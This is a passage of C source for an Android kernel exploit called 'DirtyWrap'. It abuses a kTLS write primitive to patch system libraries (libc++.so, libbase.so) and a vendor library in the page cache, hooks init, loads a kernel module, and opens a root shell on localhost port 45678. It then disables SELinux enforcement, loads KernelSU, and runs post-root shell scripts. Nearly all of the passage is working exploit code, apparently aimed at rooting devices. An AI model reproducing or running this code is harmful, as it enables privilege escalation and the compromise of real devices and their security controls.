    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static const char *detect_ko_target(void) {
    static const char *const candidates[] = {
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
        "/vendor/lib64/libstagefrighthw.so",
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        /* The crash_dump bridge does the actual open/read from its domain;
         * keep upstream's F_OK probe and its three candidates. */
        if (access(candidates[i], F_OK) == 0)
            return candidates[i];
    }
    return NULL;
}

/* Recovery blobs (original bytes of patched files) are kept across runs to
 * avoid re-reading and fsync-writing them on every boot. If any target file
 * changes (OTA), the cached blobs are discarded and recreated. */
static void validate_blob_cache(const char *vendor_target) {
    static const char *const blobs[] = {
        "crash_dump.orig", "vendor.orig", "vendor.target",
        "hook_shell.orig", "hook_tramp.orig",
    };
    struct stat st;
    char ver[256];
    snprintf(ver, sizeof(ver), "v1");
    const char *files[] = { kCrashDump, "/system/lib64/libc++.so", vendor_target };
    for (size_t i = 0; i < sizeof(files)/sizeof(files[0]); i++) {
        if (stat(files[i], &st) == 0) {
            size_t l = strlen(ver);
            snprintf(ver + l, sizeof(ver) - l, "|%s:%lld:%lld",
                     files[i], (long long)st.st_size, (long long)st.st_mtime);
        }
    }
    char vpath[224], old[256] = {0};
    snprintf(vpath, sizeof(vpath), "%s/blob_ver", g_stage);
    int fd = open(vpath, O_RDONLY | O_CLOEXEC);
    ssize_t n = -1;
    if (fd >= 0) {
        n = read(fd, old, sizeof(old) - 1);
        close(fd);
    }
    if (n > 0) {
        old[n] = 0;
        char *nl = strchr(old, '\n');
        if (nl) *nl = 0;
    }
    if (n <= 0 || strcmp(old, ver) != 0) {
        for (size_t i = 0; i < sizeof(blobs)/sizeof(blobs[0]); i++)
            stage_blob_remove(blobs[i]);
        stage_blob_write("blob_ver", ver, strlen(ver));
    }
}

static int setup(void) {
    if (preflight_paths() != 0) return 2;
    long ps = sysconf(_SC_PAGESIZE);
    if (ps != 4096) {
        printf("preflight: unsupported page size %ld (this chain currently requires 4K)\n", ps);
        return 2;
    }
    g_page_size = (size_t)ps;
    {
        /* All kernel-side markers are shared flat /dev files. Give each run
         * a unique tag (pid alone can repeat after a reboot) so stale
         * /dev/df*, /dev/dwdone* and /dev/dwfail* files cannot mask this run. */
        static const char hex[] = "0123456789abcdef";
        unsigned int v = (unsigned int)getpid() * 2654435761u;
        int r = open("/dev/urandom", O_RDONLY | O_CLOEXEC);
        if (r >= 0) {
            unsigned int rnd = 0;
            if (read(r, &rnd, sizeof(rnd)) == (ssize_t)sizeof(rnd)) v ^= rnd;
            close(r);
        }
        for (int i = 0; i < 8; i++) g_run_tag[i] = hex[(v >> ((7 - i) * 4)) & 0xf];
        g_run_tag[8] = '\0';
    }

    const char *ko_target = detect_ko_target();
    if (!ko_target) {
        printf("ERROR: no candidate vendor .so found for the module image "
               "(need an existing vendor candidate)\n");
        return 2;
    }
    libcxx_ko_target = libcxx_data + libcxx_ko_target_off;
    strncpy(libcxx_ko_target, ko_target, 63);
    libcxx_ko_target[63] = '\0';
    validate_blob_cache(libcxx_ko_target);

    /* per-run mutex path: the previous run's /dev/df would otherwise
     * permanently block the shellcode (O_EXCL) until reboot. */
    char *mutex_path = libcxx_data + libcxx_mutex_off;
    snprintf(mutex_path, 16, "/dev/df%s", g_run_tag);
    if (access(mutex_path, F_OK) == 0)
        unlink(mutex_path); /* stale mutex from an old run/boot blocks O_EXCL */
    char *fail_marker = libcxx_data + libcxx_fail_off;
    snprintf(fail_marker, 32, "/dev/dwfail%s", g_run_tag);

    /* tell bootstrap which completion marker to create */
    char conf_path[160];
    snprintf(conf_path, sizeof(conf_path), "%s/dwroot.conf", g_stage);
    int cfd = open(conf_path, O_WRONLY | O_APPEND);
    if (cfd >= 0) {
        char line[64];
        int n = snprintf(line, sizeof(line), "run_id=%s\n", g_run_tag);
        if (n < 0 || n >= (int)sizeof(line) ||
            write(cfd, line, (size_t)n) != n) {
            close(cfd);
            printf("ERROR: cannot write run_id to %s\n", conf_path);
            return 2;
        }
        close(cfd);
    } else {
        printf("ERROR: cannot append run_id to %s: %s\n", conf_path, strerror(errno));
        return 2;
    }

    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("run tag: %s\n", g_run_tag);
    if (access("/system/bin/su", X_OK) != 0 && access("/data/adb/ksu", F_OK) != 0)
        printf("note: KernelSU/su not detected; ksud late-load will be skipped (non-fatal)\n");
    if (ktls_setup() != 0) {
        printf("ERROR: kTLS unavailable - device not vulnerable to DirtyWrap\n");
        return 2;
    }
    printf("kTLS attached (DirtyWrap primitive ready)\n");
    return 0;
}

static void dump_root_log(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return;
    printf("\n=== %s ===\n", path);
    char b[512];
    ssize_t n;
    while ((n = read(fd, b, sizeof(b))) > 0)
        fwrite(b, 1, (size_t)n, stdout);
    close(fd);
    printf("=== end ===\n");
}


/* ---- root shell (rs) client (f171 test) ---- */
static int g_rs_timeout_ms = 8000;
static int rs_open_conn(char *greet, size_t greet_sz) {
    char tok[128], path[256];
    snprintf(path, sizeof(path), "%s/token", g_stage);
    int tf = open(path, O_RDONLY);
    if (tf < 0) return -1;
    ssize_t tn = read(tf, tok, sizeof(tok) - 1);
    close(tf);
    if (tn <= 0) return -1;
    tok[tn] = 0;
    for (ssize_t i = 0; i < tn; i++)
        if (tok[i] == '\n' || tok[i] == '\r') { tok[i] = 0; break; }
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct timeval tv = { .tv_sec = g_rs_timeout_ms / 1000,
                          .tv_usec = (g_rs_timeout_ms % 1000) * 1000 };
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in a = { .sin_family = AF_INET,
        .sin_addr = { .s_addr = htonl(INADDR_LOOPBACK) },
        .sin_port = htons(45678) };
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { close(s); return -1; }
    char req[200];
    int rl = snprintf(req, sizeof(req), "TOKEN %s\n", tok);
    if (write(s, req, (size_t)rl) != rl) { close(s); return -1; }
    size_t got = 0;
    while (got + 1 < greet_sz) {
        ssize_t n = read(s, greet + got, 1);
        if (n <= 0) break;
        if (greet[got] == '\n') break;
        got++;
    }
    greet[got] = 0;
    if (strncmp(greet, "DFROOT_READY", 12) != 0) { close(s); return -1; }
    return s;
}

static int rs_ping(void) {
    char greet[64];
    int s = rs_open_conn(greet, sizeof(greet));
    if (s < 0) return -1;
    close(s);
    return 0;
}

static int rs_cmd(const char *cmd, char *out, size_t outsz) {
    char greet[64];
    if (out && outsz) out[0] = 0;
    int s = rs_open_conn(greet, sizeof(greet));
    if (s < 0) return -1;
    char req[4096];
    int rl = snprintf(req, sizeof(req), "CMD %s\n", cmd);
    if (rl <= 0 || rl >= (int)sizeof(req) || write(s, req, (size_t)rl) != rl) {
        close(s);
        return -1;
    }
    size_t got = 0;
    if (out && outsz) {
        while (got + 1 < outsz) {
            ssize_t n = read(s, out + got, outsz - 1 - got);
            if (n <= 0) break;
            got += (size_t)n;
            out[got] = 0;
            /* Return as soon as the end marker arrives: a late-load child may
             * hold an inherited copy of this socket open for seconds. */
            if (strstr(out, "\n__END__ rc=")) break;
        }
        out[got] = 0;
    }
    close(s);
    if (!out) return 0;
    char *m = strstr(out, "\n__END__ rc=");
    if (!m) return -1;
    int rc = atoi(m + 12);
    *m = 0;
    return rc;
}

/* After dfroot.ko loaded (root shell rs is up, SELinux permissive):
 * 1) drop the patched vendor carrier page cache (restores original .so),
 * 2) ksud insmod the f171 3.3.2 KO patched with NOENFORCE (keeps the
 *    permissive window open so diagnostics and userspace setup are reachable),
 * 3) ksud late-load for userspace install / manager restart,
 * 4) collect dmesg + su context while still permissive,
 * 5) cleanup() runs, then ksu_post_verify() restores Enforcing and re-tests su. */

static void diag_append(const char *fmt, ...) {
    char path[256];
    snprintf(path, sizeof(path), "%s/dw_ksu_diag.txt", g_stage);
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    char buf[8192];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n > 0) {
        size_t wlen = (size_t)n < sizeof(buf) ? (size_t)n : sizeof(buf) - 1;
        ssize_t wr = write(fd, buf, wlen);
        (void)wr;
    }
    close(fd);
}

static void finalize_ksu(void) {
    printf("root shell ready on 127.0.0.1:45678\n");
    g_ksu_loaded = 1;
    int vfd = open(libcxx_ko_target, O_RDONLY);
    if (vfd >= 0) {
        (void)posix_fadvise(vfd, 0, 0, POSIX_FADV_DONTNEED);
        close(vfd);
        g_vendor_fadvised = 1;
        printf("dropped page cache for %s (restored)\n", libcxx_ko_target);
    }
    start_cleanup_async();
    tmark("cleanup forked");

    char ko_path[256], ksud_path[256];
    snprintf(ko_path, sizeof(ko_path), "%s/ksu332_noforce.ko", g_stage);
    snprintf(ksud_path, sizeof(ksud_path), "%s/ksud332", g_stage);
    diag_append("\n==== dw_f171 KSU diag run ====\n");
    if (access(ko_path, R_OK) != 0) {
        printf("WARNING: missing %s\n", ko_path);
        diag_append("missing %s\n", ko_path);
        return;
    }
    char out[8192];
    char cmd[3600];
    snprintf(cmd, sizeof(cmd),
        "[ -s /data/local/tmp/zyenv.sh ] || { "
        "Z=$(/system/bin/pidof zygote64 2>/dev/null); "
        "[ -z \"$Z\" ] && Z=$(/system/bin/pidof zygote 2>/dev/null); "
        "if [ -n \"$Z\" ]; then /system/bin/tr '\\0' '\\n' < /proc/$Z/environ | "
        "/system/bin/grep -E '^(ANDROID_[A-Za-z0-9_]+|BOOTCLASSPATH|DEX2OATBOOTCLASSPATH|EXTERNAL_STORAGE|SYSTEMSERVERCLASSPATH|PATH)=' | "
        "/system/bin/sed 's/^/export /' > /data/local/tmp/zyenv.sh; fi; }; "
        "O4=$(/system/bin/awk '/zone +Normal/{print $9; exit}' /proc/buddyinfo 2>/dev/null); "
        "case \"$O4\" in ''|*[!0-9]*) O4=0;; esac; C=0; "
        "if [ \"$O4\" -lt 64 ]; then echo 1 > /proc/sys/vm/compact_memory 2>/dev/null; C=$?; fi; "
        "echo COMPACT_RC=o4_${O4}_rc_${C}; "
        "K=%s; KO=%s; \"$K\" insmod \"$KO\" allow_shell=1; INS=$?; echo INSMOD_RC=$INS; "
        "if [ $INS -eq 0 ]; then "
        "if [ \"$C\" -eq 0 ] && [ \"$O4\" -lt 64 ]; then echo 1 > /proc/sys/vm/compact_memory 2>/dev/null; echo COMPACT2_RC=$?; else echo COMPACT2_RC=skip; fi; "
        ". /data/local/tmp/zyenv.sh 2>/dev/null; "
        "\"$K\" late-load --kmi android15-6.6 --package-name me.weishu.kernelsu --allow-shell; echo LATELOAD_RC=$?; "
        "i=0; while /system/bin/pidof ksud332 >/dev/null 2>&1 && [ $i -lt 1500 ]; do i=$((i+1)); done; echo WAITED=$i; "
        "/system/bin/ls -lZ /data/adb/ksud 2>&1; "
        "fi", ksud_path, ko_path);
    long long t_start = mono_ms();
    int irc = rs_cmd(cmd, out, sizeof(out));
    tmark("ksu setup rc=%d took %lldms", irc, mono_ms() - t_start);
    printf("ksu setup:\n%s\n", out);
    diag_append("== ksu setup rc=%d ==\n%s\n", irc, out);
    if (!strstr(out, "INSMOD_RC=0")) {
        printf("WARNING: ksud insmod failed; staying permissive for diagnostics\n");
        return;
    }
    if (!strstr(out, "LATELOAD_RC=0")) {
        printf("WARNING: ksud late-load failed (non-fatal)\n");
        diag_append("late-load failed rc!=0\n");
    }
    g_pol_ok = (strstr(out, "u:object_r:ksu_file:s0") != NULL);
    if (!g_pol_ok) {
        for (int i = 0; i < 25 && !g_pol_ok; i++) {
            usleep(20000);
            char pout[1024];
            int prc = rs_cmd("/system/bin/ls -lZ /data/adb/ksud 2>&1", pout, sizeof(pout));
            (void)prc;
            diag_append("== policy retry %d ==\n%s\n", i, pout);
            if (strstr(pout, "u:object_r:ksu_file:s0")) g_pol_ok = 1;
        }
    }
    printf("policy patch (ksu_file label on /data/adb/ksud) ok=%d\n", g_pol_ok);
    diag_append("== policy ok=%d ==\n", g_pol_ok);
    if (getenv("DW_DIAG")) {
        char dcmd[1200];
        snprintf(dcmd, sizeof(dcmd),
            "/system/bin/dmesg > %s/kmsg.txt 2>&1; echo DMESG_RC=$?; "
            "/system/bin/dmesg 2>/dev/null | /system/bin/grep -iE 'kernelsu|ksu|sepolicy|policydb|transive|avc|selinux|denied' | tail -120 > %s/kmsg_grep.txt; echo DIAG_DONE",
            g_stage, g_stage);
        rs_cmd(dcmd, out, sizeof(out));
    }
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int rc = 3;
    int andr = 0, major = 0, minor = 0;
    if (read_device_versions(&andr, &major, &minor) != 0 ||
        !select_ko_image(andr, major, minor)) {
        printf("preflight: no exact KO image for this KMI; no files were patched\n");
        goto done;
    }
    size_t padded = ((size_t)libcxx_len + 15u) & ~(size_t)15u;
    uint64_t pre_hook, pre_shell;
    uint32_t pre_insn;
    if (find_hook_target("/system/lib64/libc++.so",
                         "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                         &pre_hook, &pre_shell, &pre_insn, padded) != 0 &&
        find_hook_target("/system/lib64/libbase.so",
                         "_ZN7android4base10LogMessageD1Ev",
                         &pre_hook, &pre_shell, &pre_insn, padded) != 0) {
        printf("preflight: no usable hook/code cave; no files were patched\n");
        goto done;
    }
    if (patch_helper()) goto done;
    tmark("patch_helper done");
    if (patch_ko()) goto done;
    tmark("patch_ko done");
    int hook_rc = patch_hook("/system/lib64/libc++.so",
                             "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    /* Target selection returns 1 before writing. libbase's logging destructor
     * also runs when init reaps an orphan, and may have more executable slack. */
    if (hook_rc == 1)
        hook_rc = patch_hook("/system/lib64/libbase.so",
                             "_ZN7android4base10LogMessageD1Ev",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    if (hook_rc) goto done;
    tmark("patch_hook done");

    rc = 2;
    printf("\n=== init  ===\n");
    createOrphanProcess();
    tmark("orphan triggered");

    static const struct {
        const char *path;
        const char *msg;
        int         rc;
    } markers[] = {
        { "/dev/df",    "libc++: loading custom module",                    -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: loading config file",                   -1 },
        { "/dev/dfme0", "bootstrap: ERROR - reading config failed",          1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting SU daemon",                    -1 },
        { "/dev/sh_ok", "root-sh: shell exec works",                        -1 },
        { "/dev/rootsh_seen", "root.sh: found by bootstrap",                -1 },
        { "/dev/rootsh_ran", "root.sh: script body executed",               -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS (optional; waiting for root completion)", -1 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};
    /* ignore stale markers from previous runs */
    for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++)
        if (access(markers[j].path, F_OK) == 0) seen[j] = 1;

    char done_path[64], fail_path[64];
    snprintf(done_path, sizeof(done_path), "/dev/dwdone%s", g_run_tag);
    snprintf(fail_path, sizeof(fail_path), "/dev/dwfail%s", g_run_tag);

    for (int elapsed = 0; elapsed < 30000; elapsed += 2) {
        usleep(2000);
        if (rs_ping() == 0) {
            tmark("rs ready");
            finalize_ksu();
            tmark("finalize done");
            rc = 0;
            goto done;
        }
        if (access(done_path, F_OK) == 0) { rc = 0; goto done; }
        if (access(fail_path, F_OK) == 0) { rc = 1; goto done; }
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    dump_root_log("/dev/dfblog");
    dump_root_log("/dev/sh_id");
    dump_root_log("/dev/rootsh.log");
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

static int sh_run(const char *cmd) {
    pid_t p = fork();
    if (p == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    if (p < 0) return -1;
    int st;
    TEMP_FAILURE_RETRY(waitpid(p, &st, 0));
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

/* DW_BENCH=1: measure deterministic DirtyWrap write latency without side effects. */
static int bench_case(const char *path, const char *name, size_t off, size_t len) {
    uint8_t *orig = malloc(len), *pat = malloc(len), *chk = malloc(len);
    if (!orig || !pat || !chk) { free(orig); free(pat); free(chk); return -1; }
    int fd = open(path, O_RDONLY);
    if (fd < 0) { printf("BENCH %-22s open failed: %s\n", name, strerror(errno)); free(orig); free(pat); free(chk); return -1; }
    if (pread(fd, orig, len, (off_t)off) != (ssize_t)len) { printf("BENCH %-22s pread failed\n", name); close(fd); free(orig); free(pat); free(chk); return -1; }
    for (size_t i = 0; i < len; i++) pat[i] = (uint8_t)(orig[i] ^ 0x5A);
    close(fd);
    long long t0 = mono_ms();
    int r1 = patch_file_dw(path, (const char *)pat, len, off, 0);
    long long dt1 = mono_ms() - t0;
    int ok1 = -1;
    fd = open(path, O_RDONLY);
    if (fd >= 0) {
        if (pread(fd, chk, len, (off_t)off) == (ssize_t)len) ok1 = memcmp(chk, pat, len) == 0;
        close(fd);
    }
    long long t1 = mono_ms();
    int r2 = r1 == 0 ? patch_file_dw(path, (const char *)orig, len, off, 0) : -1;
    long long dt2 = mono_ms() - t1;
    int ok2 = -1;
    fd = open(path, O_RDONLY);
    if (fd >= 0) {
        if (pread(fd, chk, len, (off_t)off) == (ssize_t)len) ok2 = memcmp(chk, orig, len) == 0;
        close(fd);
    }
    printf("BENCH %-22s off=0x%zx len=%zu write rc=%d ok=%d %lldms restore rc=%d ok=%d %lldms\n",
           name, off, len, r1, ok1, dt1, r2, ok2, dt2);
    fflush(stdout);
    free(orig); free(pat); free(chk);
    return (r1 == 0 && ok1 == 1 && r2 == 0 && ok2 == 1) ? 0 : -1;
}

static int bench_main(void) {
    g_no_race = 1;
    g_page_size = (size_t)sysconf(_SC_PAGESIZE);
    if (g_page_size == 0) g_page_size = 4096;
    char path[256];
    snprintf(path, sizeof(path), "%s/bench.bin", g_stage);
    size_t total = 131072;
    uint8_t *orig = malloc(total), *pat = malloc(total);
    if (!orig || !pat) return 1;
    memset(orig, 0xAA, total);
    memset(pat, 0x55, total);
    int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) { printf("bench: create %s failed: %s\n", path, strerror(errno)); return 1; }
    size_t done = 0;
    while (done < total) {
        ssize_t w = write(fd, orig + done, total - done);
        if (w <= 0) break;
        done += (size_t)w;
    }
    fsync(fd);
    close(fd);
    static const struct { size_t off, len; const char *name; } cases[] = {
        { 0, 16, "scratch 16B @0" },
        { 48, 16, "scratch 16B @48" },
        { 4096, 640, "scratch 640B @4096" },
        { 8192 + 64, 640, "scratch 640B @8256" },
        { 16384, 2072, "scratch 2072B @16384" },
        { 32768, 10568, "scratch 10568B @32768" },
    };
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        long long t0 = mono_ms();
        int r = patch_file_dw(path, (const char *)(pat + cases[i].off), cases[i].len,
                              cases[i].off, 0);
        long long dt = mono_ms() - t0;
        uint8_t *chk = malloc(cases[i].len);
        int ok = -1;
        int rf = open(path, O_RDONLY);
        if (rf >= 0 && chk) {
            if (pread(rf, chk, cases[i].len, (off_t)cases[i].off) == (ssize_t)cases[i].len)
                ok = memcmp(chk, pat + cases[i].off, cases[i].len) == 0;
            close(rf);
        }
        free(chk);
        printf("BENCH %-22s len=%zu rc=%d verify=%d %lldms\n", cases[i].name, cases[i].len, r, ok, dt);
        fflush(stdout);
    }
    unlink(path);
    /* real system file test on non-ALLOC (never mapped) sections of libc++.so */
    bench_case("/system/lib64/libc++.so", "libcxx .shstrtab 16B", 0xfde48 + 0x40, 16);
    bench_case("/system/lib64/libc++.so", "libcxx debugdata 16B", 0xfdf94 + 0x40, 16);
    bench_case("/system/lib64/libc++.so", "libcxx debugdata 640B", 0xfdf94 + 0x80, 640);
    bench_case("/system/lib64/libc++.so", "libcxx debugdata 2072B", 0xfdf94 + 0x80, 2072);
    free(orig);
    free(pat);
    return 0;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    g_t0_ms = mono_ms();
    if (argc > 1 && argv[1][0] == '/') g_stage = argv[1];
    if (getenv("DW_BENCH")) return bench_main();
    {
        char dp[256];
        snprintf(dp, sizeof(dp), "%s/dw_ksu_diag.txt", g_stage);
        int dfd = open(dp, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (dfd >= 0) close(dfd);
    }
    int s = setup();
    if (s != 0) return s;
    tmark("setup done");
    int rc = exploit();
    int clean_rc = finish_cleanup();
    tmark("cleanup done rc=%d", clean_rc);
    if (clean_rc != 0 && rc == 0) rc = 4;
    if (rc == 0) {
        /* su is live now. Run the post-root hook as shell/app-domain root:
         * the umh/bootstrap domain (e.g. oplus_shell) cannot reach the
         * package service, but a normal shell domain can. */
        char sh_path[192];
        snprintf(sh_path, sizeof(sh_path), "%s/root.sh", g_stage);
        if (access("/system/bin/su", X_OK) == 0 && access(sh_path, F_OK) == 0) {
            printf("\n=== post-root hook ===\n");
            fflush(stdout);
            int h = -1;
            for (int i = 0; i < 8; i++) {
                char cmd[256];
                snprintf(cmd, sizeof(cmd), "/system/bin/su -c 'sh %s'", sh_path);
                h = sh_run(cmd);
                if (h == 0) break;
                usleep(1000000);   /* su may be ETXTBSY right after late-load */
            }
            printf("post-root hook exit=%d\n", h);
            dump_root_log("/dev/rootsh.log");
        }
        if (g_ksu_loaded) {
            printf("\n=== verify (KernelSU) ===\n");
            fflush(stdout);
            char out[8192];
            g_rs_timeout_ms = 300;
            int erc = rs_cmd("echo 1 > /sys/fs/selinux/enforce", out, sizeof(out));
            g_rs_timeout_ms = 8000;
            printf("set enforcing via rs (rc=%d):\n%s\n", erc, out);
            tmark("enforce set (rc=%d)", erc);
            diag_append("== set enforcing rc=%d ==\n%s\n", erc, out);
            int enf_ok = 0;
            int efd = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (efd >= 0) {
                char eb[8] = {0};
                ssize_t en = read(efd, eb, sizeof(eb) - 1);
                close(efd);
                enf_ok = (en > 0 && eb[0] == '1');
                printf("app read enforce=%s\n", en > 0 ? eb : "?");
            } else if (errno == EACCES) {
                enf_ok = 1;
                printf("app read enforce: EACCES (SELinux Enforcing)\n");
            } else {
                printf("app read enforce errno=%d\n", errno);
            }
            diag_append("== enforce check ok=%d ==\n", enf_ok);
            tmark("verify done enf_ok=%d pol_ok=%d", enf_ok, g_pol_ok);
            if (g_pol_ok && enf_ok) {
                printf("verify: KernelSU OK (policy patched: ksu domain/rules; SELinux Enforcing; manager su available)\n");
            } else {
                printf("verify: KernelSU check FAILED (policy_ok=%d enforce_ok=%d); see %s/dw_ksu_diag.txt\n", g_pol_ok, enf_ok, g_stage);
                rc = 5;
            }
        } else {
            printf("\n=== verify (via root shell) ===\n");
            fflush(stdout);
            {
                char out[8192];
                int vrc = rs_cmd("id; echo enforce=$(cat /sys/fs/selinux/enforce 2>&1); getenforce 2>&1", out, sizeof(out));
                printf("%s\n", out);
                printf("rs_cmd rc=%d\n", vrc);
                if (vrc != 0 || !strstr(out, "uid=0(root)") ||
                    (!strstr(out, "enforce=0") && !strstr(out, "Permissive"))) {
                    printf("verify: root shell or permissive check failed\n");
                    rc = 5;
                }
            }
        }
    }
    return rc;
}
